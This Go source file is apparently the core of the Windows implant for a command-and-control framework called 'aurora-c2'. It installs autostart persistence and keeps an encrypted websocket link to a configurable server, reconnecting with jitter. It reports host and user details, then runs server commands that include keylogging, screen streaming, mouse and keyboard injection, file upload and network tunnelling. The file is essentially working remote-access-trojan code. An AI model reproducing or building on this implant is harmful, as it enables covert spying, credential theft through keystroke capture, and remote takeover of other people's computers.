// Package agent implements the Aurora Windows client: transport, command
// dispatch and session-scoped state.
package agent

import (
	"context"
	"crypto/sha256"
	"crypto/tls"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"log/slog"
	"math/rand"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"time"

	"github.com/gorilla/websocket"

	"aurora-c2/agent/internal/win"
	"aurora-c2/pkg/agentcfg"
	"aurora-c2/pkg/ids"
	"aurora-c2/pkg/protocol"
	"aurora-c2/pkg/secure"
)

// Version is reported in the hello message.
const Version = "1.0.0"

const (
	writeWait  = 15 * time.Second
	pongWait   = 75 * time.Second
	maxMessage = 64 << 20
)

// Agent is a single logical agent installation.
type Agent struct {
	cfg      agentcfg.Config
	log      *slog.Logger
	id       string
	name     string
	hostname string
	username string
}

// New prepares an agent instance and loads/creates its persistent identity.
func New(cfg agentcfg.Config, log *slog.Logger) (*Agent, error) {
	if log == nil {
		log = slog.Default()
	}
	a := &Agent{
		cfg:      cfg,
		log:      log,
		hostname: win.Hostname(),
		username: win.Username(),
		name:     strings.TrimSpace(cfg.Name),
	}
	if a.name == "" {
		a.name = a.hostname
	}
	id, err := loadOrCreateID(cfg.LicenseKey)
	if err != nil {
		log.Warn("could not persist agent identity; using an ephemeral id", "err", err)
		id = ids.New()
	}
	a.id = id
	return a, nil
}

// ID returns the agent's persistent identifier.
func (a *Agent) ID() string { return a.id }

func loadOrCreateID(licenseKey string) (string, error) {
	base, err := os.UserConfigDir()
	if err != nil {
		return "", err
	}
	sum := sha256.Sum256([]byte(licenseKey))
	dir := filepath.Join(base, "Aurora", "Agents")
	if err := os.MkdirAll(dir, 0o700); err != nil {
		return "", err
	}
	path := filepath.Join(dir, "agent-"+hex.EncodeToString(sum[:8])+".id")
	if b, err := os.ReadFile(path); err == nil {
		if id := strings.TrimSpace(string(b)); id != "" {
			return id, nil
		}
	}
	id := ids.New()
	if err := os.WriteFile(path, []byte(id), 0o600); err != nil {
		return "", err
	}
	return id, nil
}

func buildWSURL(raw string) (string, error) {
	u, err := url.Parse(strings.TrimSpace(raw))
	if err != nil {
		return "", err
	}
	switch u.Scheme {
	case "http", "ws":
		u.Scheme = "ws"
	case "https", "wss":
		u.Scheme = "wss"
	default:
		return "", fmt.Errorf("unsupported server scheme %q", u.Scheme)
	}
	if u.Host == "" {
		return "", errors.New("server URL has no host")
	}
	u.Path = strings.TrimRight(u.Path, "/") + "/ws/agent"
	u.RawQuery = ""
	u.Fragment = ""
	return u.String(), nil
}

// Run maintains the C2 connection until ctx is cancelled.
func (a *Agent) Run(ctx context.Context) error {
	if a.cfg.Persist {
		name := win.PersistName(a.name)
		if err := win.InstallPersistence("run", name, ""); err != nil {
			a.log.Warn("autostart installation failed", "err", err)
		}
	}
	if a.cfg.StartupDelaySec > 0 {
		a.log.Info("startup delay", "seconds", a.cfg.StartupDelaySec)
		timer := time.NewTimer(time.Duration(a.cfg.StartupDelaySec) * time.Second)
		select {
		case <-ctx.Done():
			timer.Stop()
			return nil
		case <-timer.C:
		}
	}

	backoff := time.Second
	for {
		if ctx.Err() != nil {
			return nil
		}
		started := time.Now()
		err := a.connectOnce(ctx)
		if err != nil && ctx.Err() == nil {
			a.log.Warn("connection lost", "err", err)
		}
		if time.Since(started) > 45*time.Second {
			backoff = time.Second
		}
		jitter := time.Duration(rand.Int63n(int64(backoff / 2)))
		select {
		case <-ctx.Done():
			return nil
		case <-time.After(backoff + jitter):
		}
		backoff *= 2
		if backoff > 30*time.Second {
			backoff = 30 * time.Second
		}
	}
}

func (a *Agent) connectOnce(ctx context.Context) error {
	wsURL, err := buildWSURL(a.cfg.ServerURL)
	if err != nil {
		return err
	}
	dialer := &websocket.Dialer{
		HandshakeTimeout: 15 * time.Second,
		Proxy:            http.ProxyFromEnvironment,
		TLSClientConfig:  &tls.Config{InsecureSkipVerify: a.cfg.InsecureTLS}, //nolint:gosec
	}
	ws, resp, err := dialer.DialContext(ctx, wsURL, nil)
	if err != nil {
		if resp != nil {
			_ = resp.Body.Close()
			return fmt.Errorf("dial: %w (http %d)", err, resp.StatusCode)
		}
		return fmt.Errorf("dial: %w", err)
	}
	if resp != nil {
		_ = resp.Body.Close()
	}
	defer ws.Close()
	ws.SetReadLimit(maxMessage)

	cipher, err := secure.NewFromLicense(a.cfg.LicenseKey)
	if err != nil {
		return err
	}

	hello := protocol.Hello{
		AgentID:      a.id,
		LicenseKey:   a.cfg.LicenseKey,
		Name:         a.name,
		Hostname:     a.hostname,
		Username:     a.username,
		OS:           "windows",
		Arch:         runtime.GOARCH,
		Version:      Version,
		PID:          os.Getpid(),
		Capabilities: protocol.Capabilities,
	}
	helloEnv, err := protocol.NewEnvelope(protocol.TypeHello, "", hello)
	if err != nil {
		return err
	}
	rawHello, err := helloEnv.Marshal()
	if err != nil {
		return err
	}
	_ = ws.SetWriteDeadline(time.Now().Add(writeWait))
	if err := ws.WriteMessage(websocket.TextMessage, rawHello); err != nil {
		return err
	}

	_ = ws.SetReadDeadline(time.Now().Add(25 * time.Second))
	mt, data, err := ws.ReadMessage()
	if err != nil {
		return fmt.Errorf("awaiting welcome: %w", err)
	}
	if mt == websocket.TextMessage {
		var env protocol.Envelope
		_ = json.Unmarshal(data, &env)
		if env.Type == protocol.TypeError {
			msg, _ := protocol.Decode[protocol.ErrorMessage](env.Payload)
			return fmt.Errorf("enrollment rejected: %s", msg.Message)
		}
		return errors.New("unexpected pre-handshake response")
	}
	if mt != websocket.BinaryMessage {
		return errors.New("unexpected welcome frame type")
	}
	plain, err := cipher.Open(data)
	if err != nil {
		return fmt.Errorf("welcome decrypt: %w", err)
	}
	var welcomeEnv protocol.Envelope
	if err := json.Unmarshal(plain, &welcomeEnv); err != nil {
		return err
	}
	if welcomeEnv.Type != protocol.TypeWelcome {
		return fmt.Errorf("expected welcome, got %q", welcomeEnv.Type)
	}
	welcome, err := protocol.Decode[protocol.Welcome](welcomeEnv.Payload)
	if err != nil {
		return err
	}
	heartbeat := 15
	if welcome.HeartbeatSec >= 5 {
		heartbeat = welcome.HeartbeatSec
	}
	if a.cfg.HeartbeatSec >= 5 {
		heartbeat = a.cfg.HeartbeatSec
	}

	sess := &session{
		agent:    a,
		ws:       ws,
		cipher:   cipher,
		send:     make(chan []byte, 2048),
		closed:   make(chan struct{}),
		displays: map[string]chan struct{}{},
		uploads:  map[string]*uploadState{},
		tunnels:  map[string]*tunnelState{},
	}
	a.log.Info("connected", "agent", a.id, "welcomeAgent", welcome.AgentID, "heartbeatSec", heartbeat)

	go sess.writeLoop()
	go sess.heartbeatLoop(time.Duration(heartbeat) * time.Second)
	sess.readLoop()
	sess.cleanup()
	a.log.Info("disconnected", "agent", a.id)
	return nil
}

type session struct {
	agent  *Agent
	ws     *websocket.Conn
	cipher *secure.Cipher
	send   chan []byte

	closed    chan struct{}
	closeOnce sync.Once

	keylogMu   sync.Mutex
	keylogger  *win.Keylogger
	keylogStop chan struct{}
	keylogDone chan struct{}

	displayMu sync.Mutex
	displays  map[string]chan struct{}

	uploadMu sync.Mutex
	uploads  map[string]*uploadState

	tunnelMu sync.Mutex
	tunnels  map[string]*tunnelState
}

func (s *session) close() {
	s.closeOnce.Do(func() {
		close(s.closed)
		_ = s.ws.Close()
	})
}

func (s *session) enqueue(env *protocol.Envelope) error {
	raw, err := env.Marshal()
	if err != nil {
		return err
	}
	select {
	case <-s.closed:
		return errors.New("session closed")
	default:
	}
	select {
	case s.send <- raw:
		return nil
	case <-s.closed:
		return errors.New("session closed")
	case <-time.After(10 * time.Second):
		return errors.New("send queue full")
	}
}

func (s *session) emit(kind string, data any) {
	raw, err := json.Marshal(data)
	if err != nil {
		return
	}
	env, err := protocol.NewEnvelope(protocol.TypeEvent, "", protocol.Event{Kind: kind, Data: raw})
	if err != nil {
		return
	}
	_ = s.enqueue(env)
}

func (s *session) writeLoop() {
	for {
		select {
		case <-s.closed:
			return
		case raw := <-s.send:
			frame := s.cipher.Seal(raw)
			_ = s.ws.SetWriteDeadline(time.Now().Add(writeWait))
			if err := s.ws.WriteMessage(websocket.BinaryMessage, frame); err != nil {
				s.close()
				return
			}
		}
	}
}

func (s *session) heartbeatLoop(interval time.Duration) {
	ticker := time.NewTicker(interval)
	defer ticker.Stop()
	for {
		select {
		case <-s.closed:
			return
		case <-ticker.C:
			env, err := protocol.NewEnvelope(protocol.TypeHeartbeat, "", protocol.Heartbeat{TS: time.Now().UnixMilli()})
			if err != nil {
				continue
			}
			if err := s.enqueue(env); err != nil {
				return
			}
		}
	}
}

func (s *session) readLoop() {
	s.ws.SetPingHandler(func(appData string) error {
		_ = s.ws.SetReadDeadline(time.Now().Add(pongWait))
		return s.ws.WriteControl(websocket.PongMessage, []byte(appData), time.Now().Add(writeWait))
	})
	s.ws.SetPongHandler(func(string) error {
		_ = s.ws.SetReadDeadline(time.Now().Add(pongWait))
		return nil
	})
	for {
		_ = s.ws.SetReadDeadline(time.Now().Add(pongWait))
		mt, data, err := s.ws.ReadMessage()
		if err != nil {
			return
		}
		if mt != websocket.BinaryMessage {
			continue
		}
		plain, err := s.cipher.Open(data)
		if err != nil {
			s.agent.log.Warn("frame authentication failed")
			return
		}
		var env protocol.Envelope
		if err := json.Unmarshal(plain, &env); err != nil {
			continue
		}
		switch env.Type {
		case protocol.TypeCommand:
			s.handleCommand(&env)
		case protocol.TypeError:
			msg, _ := protocol.Decode[protocol.ErrorMessage](env.Payload)
			s.agent.log.Warn("server error", "message", msg.Message)
		default:
			// welcome is not repeated; ignore unknown frames
		}
	}
}

func (s *session) handleCommand(env *protocol.Envelope) {
	var cmd protocol.Command
	if err := json.Unmarshal(env.Payload, &cmd); err != nil {
		return
	}
	switch cmd.Type {
	// Order-sensitive or latency-critical commands run inline on the read
	// loop so chunk, tunnel and input streams keep their order. Tunnel opens are
	// included so a close (or session teardown) can never overtake a dial that
	// is still in progress and leak the socket.
	case protocol.CmdFileUploadBegin, protocol.CmdFileUploadChunk, protocol.CmdFileUploadEnd,
		protocol.CmdTunnelOpen, protocol.CmdTunnelData, protocol.CmdTunnelClose,
		protocol.CmdInputMouse, protocol.CmdInputKey, protocol.CmdInputText,
		protocol.CmdDisplayStart, protocol.CmdDisplayStop, protocol.CmdKeylogStart, protocol.CmdKeylogStop:
		reply := s.safeDispatch(env.ID, &cmd)
		s.sendReply(env.ID, &cmd, reply)
	default:
		go func() {
			reply := s.safeDispatch(env.ID, &cmd)
			s.sendReply(env.ID, &cmd, reply)
		}()
	}
}

func (s *session) safeDispatch(id string, cmd *protocol.Command) (rep *reply) {
	defer func() {
		if r := recover(); r != nil {
			s.agent.log.Error("command handler panic", "type", cmd.Type, "panic", fmt.Sprint(r))
			rep = errReply("internal handler error")
		}
	}()
	return s.dispatch(id, cmd)
}

func (s *session) sendReply(envID string, cmd *protocol.Command, rep *reply) {
	if rep == nil || cmd.NoReply {
		return
	}
	id := envID
	if rep.ID != "" {
		id = rep.ID
	}
	res := rep.Result
	if res.Status == "" {
		res.Status = "ok"
	}
	env, err := protocol.NewEnvelope(protocol.TypeResult, id, res)
	if err != nil {
		return
	}
	if err := s.enqueue(env); err != nil {
		return
	}
	if rep.After != nil {
		go rep.After()
	}
}

func (s *session) cleanup() {
	s.close()
	s.stopKeylog()
	s.stopAllDisplays()
	s.closeAllTunnels()
	s.cleanupUploads()
}
